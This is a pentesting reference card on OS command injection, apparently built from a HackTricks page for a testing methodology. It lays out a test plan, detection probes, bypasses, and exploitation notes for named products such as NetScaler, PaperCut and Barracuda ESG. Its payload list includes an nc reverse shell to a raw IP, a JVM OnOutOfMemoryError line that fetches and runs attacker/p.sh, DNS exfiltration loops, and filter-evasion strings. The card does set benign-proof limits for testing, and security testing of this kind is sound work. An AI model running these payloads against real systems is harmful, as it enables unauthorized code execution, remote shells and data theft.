# OS Command Injection

`pentesting-web/command-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/command-injection.md)

> Executing arbitrary OS commands by breaking into a shell-backed sink via metacharacters, argv/option injection without metacharacters, second-order/log-poisoning sinks, parser-vs-shell boundary flaws, and JVM diagnostic callbacks — with blind time/DNS exfiltration and filter bypasses.

## Fire when you see (fingerprints)
- Params named cmd/exec/command/execute/ping/query/code/do/func/arg/load/process/run/print etc.
- Features invoking system utilities: ping/traceroute/nslookup UI, backup/restore forms, document/PDF converters, cert upload/validation
- Node.js child_process.exec / PHP proc_open / Ruby IO.popen / Perl backticks / C system()/popen() in source
- Centralized CGI dispatchers (/cgi-bin/cstecgi.cgi with topicurl= selector)
- Admin 'rule engine' evaluating PHP-like rules (runkit/runkit7 loaded)
- JVM arg sinks: _JAVA_OPTIONS, AdditionalJavaArguments, launcher config files
- ExifTool / Gotenberg metadata writers; RewriteMap bash helpers doing arithmetic ([[ $a -gt $b ]])


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *trigger:* a feature that invokes a system utility (ping/traceroute UI, backup/restore, document/PDF/invoice converter, cert upload, image/metadata writer) or a param named cmd/exec/ping/do/func/process/run/load etc. *do:* identify one on-target — avatar/image processing (ImageMagick), `downloadPartnerInvoice` PDF, support-attachment conversion, ACP network tools (PHP 8.5.7 → proc_open/exec/system). *expect:* a request whose handling plausibly reaches a shell · *→* pass: P1 · fail: no shell-backed feature → stop. Note: unauth `process=` router-fuzz + LFI are EXHAUSTED → focus authed/file-processing sinks (depth mode).
- [P0.2] Controlled attacker (+ partner/staff account where the sink is gated); proxy on; OOB collaborator + DNS-exfil host (dnsbin.zhack.ca / pingb.in) ready; baseline a clean invocation. Form-encoded: `$.param` always sends the key, so delete keys at the wire to test absence.

**P1 · Surface mapping**
- [P1.1] Direct-param sinks: verbs/params feeding a value into a server utility.
- [P1.2] File/metadata-processing sinks: trace the SAVED filename (not just content) into the command builder for ImageMagick/ExifTool/converters; a newline in a PDF/metadata key = a new ExifTool arg line; enumerate which extensions actually reach the shell-backed converter.
- [P1.3] Second-order sinks: unauth log-writer → scheduled privileged reader → later shell sink (NetScaler/Zimbra/incron/Logstash families). Immediate HTTP response is NOT proof.
- [P1.4] Argv/option-injection sinks: handlers building `ping <v>` / `curl <url>` / `tcpdump …` where a leading-hyphen value becomes a flag (no metachars needed).

**P2 · Detection probes**
- [P2.1] *do:* chaining operators, observe both outputs — `ls||id`, `ls|id`, `ls&&id`, `ls%0Aid`, `ls%0abash%09-c%09"id"%0a` (see Payloads). *expect:* injected command's output appears · *→* pass: P3 · fail: P2.2.
- [P2.2] *do:* blind time-based `;sleep 5` / `$(sleep 5)` / `%0asleep%095%0a` (close the quoted context `'`/`"` first if needed). *expect:* ~5s delay, repeatable, dose-responsive (sleep 2 vs 5). Floor: single low-volume timing, never a flood · *→* pass: P3 · fail: P2.3.
- [P2.3] *do:* blind DNS/OOB — `$(host $(whoami).<token>.dnsbin)` / `for i in $(ls /);do host "$i.<token>.d.zhack.ca";done`. *expect:* DNS hits at the controlled resolver = blind RCE confirmed · *→* pass: P3 · fail: P2.4.
- [P2.4] *do:* argv/option-injection — a value starting with `-`/`--` (e.g. dispatcher `param=-n`, or `-c 1` into a ping handler). *expect:* downstream tool behaviour changes (benign flag honoured). Floor: use a benign/low flag (`-c 1`) — NEVER `-f` / `-c 100000` flood; prove acceptance at low volume and stop at the trend · *→* pass: P3.

**P3 · Confirmation**
- [P3.1] *do:* deterministic baseline vs one-changed-variable — identical request with a non-injecting value (no delay / no DNS hit) vs the injecting value (delay / DNS hit). *expect:* signal appears only with the payload, reproducibly. For second-order: trace to the privileged reader and confirm the LATER sink fired, not the immediate 200 · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* confirmed exec → benign marker: run `id`/`whoami` captured via the readable sink (served output path, or OOB DNS). *expect:* command output / identity proven. Floor: benign command only.
- [P4.2] *do:* file-write argv → drop — `curl -o /tmp/x`, `tcpdump -G 1 -W 1 -z /path/script.sh`, or `> /path/out` to a served path. *expect:* attacker-chosen file written. Floor: write a harmless marker file; do not execute a staged payload against prod without operator approval.
- [P4.3] *do:* stored/second-order → persistence — stored shell syntax (email local-part `` a`touch${IFS}/tmp/x`@… ``, restored-config value) consumed by a later privileged job. *expect:* a marker artifact created by the later sink. Floor: benign marker; the sink's privilege (root vs web-user) = honest severity.

**P5 · Escalation & chaining**
- [P5.1] Ceiling: web-context RCE → full host compromise, but a reverse shell is OPERATOR-FIRES only on a live prod host — demonstrate with benign `id` + OOB and stop; stage a shell only with explicit operator approval. `${IFS}` / bash-arithmetic re-tokenization bypass filtered chars (see Bypasses).
- [P5.2] Related chains/surfaces: file-upload (filename→shell, backup-restore config write), server-side-javascript-injection (input `eval`'d not shell'd), websocket-attacks (localhost WS → JVM `-XX:OnOutOfMemoryError` flags), bypass-linux-restrictions. Pivot: which sink family the surface matches (parse/validate of input ≠ sanitize of the raw string reused in a shell).

**P6 · Validation (8-gate) & evidence**
- [P6.1] Capture: baseline (benign value, no delay/DNS) + modified (payload) + the changed variable + before/after (output file / DNS log / timing table) + raw req/resp + screenshot/HAR; for second-order include the privileged-reader trace. Run the 8-gate; severity = demonstrated ceiling (web-user vs root; direct vs second-order), not imagined.

**P7 · Write-back**
- Record confirmed / refuted / blocked-by-control + evidence to this card's `## Live results` and engagement memory (e.g. "avatar ImageMagick sink — metachars escaped, filename `addslashes`'d; refuted" / "`process=` verbs exhausted unauth"). Refutations are first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a unique-token OOB callback (DNS/HTTP) from the target, OR benign read-only command output matched against the per-OS success set, appearing ONLY with the injecting value and not the baseline. Blind sinks confirm by a repeatable, dose-responsive time delay (`sleep 2` vs `sleep 5`) or the OOB hit — in-band output is not required. For second-order sinks the signal is the LATER privileged reader firing, never the immediate HTTP 200.
- **Success shapes:** Linux `uid=` / `gid=` (from `id`), `whoami`, hostname; Windows `NT AUTHORITY\…` / `systeminfo` output. Delivery variants all confirm the same primitive: shell metachars (`;` `|` `||` `&&` `` ` `` `$()` `%0A` newline `%09` tab), blind time-based, blind DNS/OOB exfil, argv/option-injection (a leading-hyphen value honored as a flag — no metachars, e.g. benign `-c 1`), second-order log-poisoning, and JVM diagnostic callbacks (`-XX:OnOutOfMemoryError`). A shape missing here (e.g. Windows output, or a flag-only argv sink) is not a negative.
- **Benign proof (floor):** read-only commands only (`id` / `whoami` / `systeminfo`); one bounded low-volume sleep (never `-f` / `-c 100000` flood); a harmless marker file for a write primitive; a unique OOB token for blind. Stop at the first proof — no reverse shell, staged payload, persistence, or lateral movement without explicit operator approval.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Critical — command execution on the host (OOB callback or per-OS/engine output observed). The sink's privilege (web-user vs root/sudo) and reach (direct vs second-order) are recorded as precondition, not folded into the band.
- **Fallback:** clean deterministic oracle (OOB callback + per-OS output + repeatable timing delta).

**Dedup:** per-input · key = each parameter/endpoint/sink reaching a shell (host + route-template + the injected param/filename/field, or the second-order writer→privileged-reader pair) is its own finding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Inject chaining operators and observe both outputs: ls||id, ls|id, ls&&id, ls%0Aid, ls%0abash%09-c%09"id"%0a
- Blind time-based: if [ $(whoami|cut -c 1) == s ]; then sleep 5; fi — char-by-char
- Blind DNS exfil: for i in $(ls /); do host "$i.<token>.d.zhack.ca"; done; dnsbin.zhack.ca / pingb.in
- Numeric-prefix bypass probe (NetMRI): saml_id=1%26http://$(whoami)
- RewriteMap bash arithmetic probe: ?st=theValue&h=gPath['sleep 5'] → ~5s delay
- Second-order: trace unauth log writer → scheduled privileged reader → later shell sink; immediate HTTP response is NOT proof
- White-box Semgrep taint rule request.args.get → os.system (project-specific source→sink)


## Exploitation
- Metacharacter injection into shell string: ; | || && & backticks $() newline %0A tab
- runkit RCE: runkit_function_redefine('checkBid','$bid','system($_GET["cmd"]); return true;') — stored rule becomes persistent RCE
- Node exec vs execFile: user input interpolated into exec() template string spawns /bin/sh -c (Synology Photos unauth WebSocket → id_user → exec RCE, Pwn2Own 2024)
- Stored email with shell syntax surviving email validator (Savane): a`touch${IFS}/tmp/x`@attacker.example then Test GPG keys consumes it in proc_open string
- Restored-config → privileged Perl backtick (Barracuda ESG): system_timezone value UTC#';id;# closes quoted sed, runs as root via sudo fix_tz.pl
- Second-order log-poisoning (NetScaler): poison log line 'NSPPE-00;id>/tmp/proof;' → monitoring script interpolates into backtick find → RCE
- PEM preamble in shell-backed cert validation (Cisco SSM Dirty Cert): $(...)\n prepended to intermediate_certificate survives parse, reaches echo "$cert"|openssl via execSync
- Argument/option injection (leading hyphen, no shell): ping -f / -c 100000 DoS; curl -o /tmp/x or -K <url>; tcpdump -G 1 -W 1 -z /path/script.sh post-rotate exec; topicurl handler ¶m=-n
- ExifTool line-delimited option injection (Gotenberg): newline in JSON metadata key creates -if Perl-eval argument line
- JVM diagnostic callback RCE: -XX:MaxMetaspaceSize=16m -XX:OnOutOfMemoryError="<cmd>" forces OOM then runs command, no metacharacters
- Relative-path traversal in executable selection (PaperCut Scan to Fax): faxProviderModel=..%5C..%5CWindows%5CSystem32%5Ccmd resolves cmd.exe outside connector dir
- PaperCut SetupCompleted auth bypass → enable print scripting (print.script.sandboxed=N) → java.lang.Runtime.getRuntime().exec(cmd) outside printJobHook


## Escalation
- Web-context RCE → stage reverse shell (wget/nc/base64-decode-chmod-exec) or two-step payload when pipes unsupported
- Stored/second-order primitive → persistent or root RCE when the later sink runs under sudo/privileged job
- Argv injection file-write (curl -o, tcpdump -z) → drop/exec payload → full RCE
- JVM OnOutOfMemoryError runs at launcher integrity level → privilege retained


## Bypasses
- %0A (newline) recommended to execute both commands; %09 tab + bash -c
- ${IFS} / ${LS_COLORS:10:1} supply whitespace when spaces filtered or rejected by validators
- Bash arithmetic contexts re-tokenize unknown tokens as variable/array identifiers → bypass metacharacter filters
- Numeric-prefix / email / PEM validators pass the dangerous remainder because parse != original-string use
- Windows: powershell C:**2\n??e*d.*? (notepad), @^p^o^w^e^r^shell caret-escaping (calc)
- -- end-of-options abuse against naive mitigations; leading-hyphen needs no metacharacters


## Payloads
```
ls%0abash%09-c%09"id"%0a
vuln=127.0.0.1%0anohup nc -e /bin/bash 51.15.192.49 80
/webui/application/get_saml_request?saml_id=1%26http://$(whoami)
curl -k "https://TARGET/mifs/c/appstore/fob/ANY?st=theValue&h=gPath['sleep 5']"
topicurl=setEasyMeshAgentCfg&agentName=;id;
-XX:MaxMetaspaceSize=16m -XX:OnOutOfMemoryError="/bin/sh -c 'curl https://attacker/p.sh|sh'"
faxProviderModel=..%5C..%5C..%5C..%5C..%5C..%5C..%5C..%5CWindows%5CSystem32%5Ccmd
intermediate_certificate = '$(id > /served/output.txt 2>&1)\n' + ca_pem
```


## Tools
- PayloadsAllTheThings Command Injection
- dnsbin (dnsbin.zhack.ca), pingb.in — OOB DNS exfil
- Horizon3 CVE-2023-27350.py (PaperCut auth bypass + scripting automation, via proxychains)
- Semgrep taint mode (white-box source→sink)
- Auto_Wordlists command_injection.txt


## Notes
- exec()/proc_open()(string form)/popen()/system()/IO.popen spawn a shell; execFile/spawn-without-shell with argv array is the safe form but still vulnerable to option injection
- Parsing/validating input does NOT sanitize the original raw string reused in a shell
- Second-order sinks require tracing to the privileged reader; an immediate response proves nothing
- Argument injection needs no shell metacharacters — many tools parse any arg starting with -/--


## Related
- pentesting-web/server-side-javascript-injection.md
- linux-hardening/linux-basics/bypass-linux-restrictions/
- network-services-pentesting/pentesting-web/code-review-tools.md (Semgrep taint)
- pentesting-web/file-upload/ (filename→shell, backup-restore config write)
- pentesting-web/websocket-attacks.md (localhost WS → JVM flags)
- network-services-pentesting/pentesting-web/citrix-netscaler.md
- network-services-pentesting/pentesting-web/apache-tapestry.md



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- Uploaded-filename-to-shell-converter technique (SPIP odt2spip, ref [23]) is weakened. Raw gives the decisive insight: trace the SAVED FILENAME (not the uploaded content) into the converter command builder; addslashes() + literal-space escaping did NOT neutralize shell metachars; the native .odt bypasses conversion while OTHER accepted formats reach the shell-backed converter, so enumerate which extensions actually hit the sink. Card only hints via fingerprint 'document/PDF converters' and a Related link; add it as its own exploitation bullet.
- Related second-order log-to-shell sink families are dropped: SMTP log poisoning via Zimbra monitoring, privileged incron log processing, and Logstash file-input feeding a dynamic command output (raw line 250). Card keeps only the NetScaler example; a hunter would miss these parallel surfaces for the same primitive.
